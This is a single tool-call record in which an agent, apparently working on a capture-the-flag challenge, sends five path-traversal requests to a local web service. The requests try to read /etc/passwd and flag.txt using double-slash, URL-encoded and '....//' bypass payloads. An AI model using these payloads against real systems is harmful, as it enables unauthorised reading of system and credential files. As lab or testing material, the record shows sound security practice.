# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"abs_passwd","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3//etc/passwd"},"reason":"双斜杠绝对路径注入","tool_name":"do_http_request"},{"identifier":"enc_abs","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/%2fetc%2fpasswd"},"reason":"编码绝对路径","tool_name":"do_http_request"},{"identifier":"one_level","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2fflag.txt"},"reason":"一层编码穿越读 flag.txt","tool_name":"do_http_request"},{"identifier":"dotdot_slash","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/....//flag.txt"},"reason":"四点绕过穿越","tool_name":"do_http_request"},{"identifier":"known_img_trav","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2ffront_image_1.jpeg"},"reason":"一层穿越现有文件对照基线","tool_name":"do_http_request"}],"identifier":"s3_abs_traversal"}
```

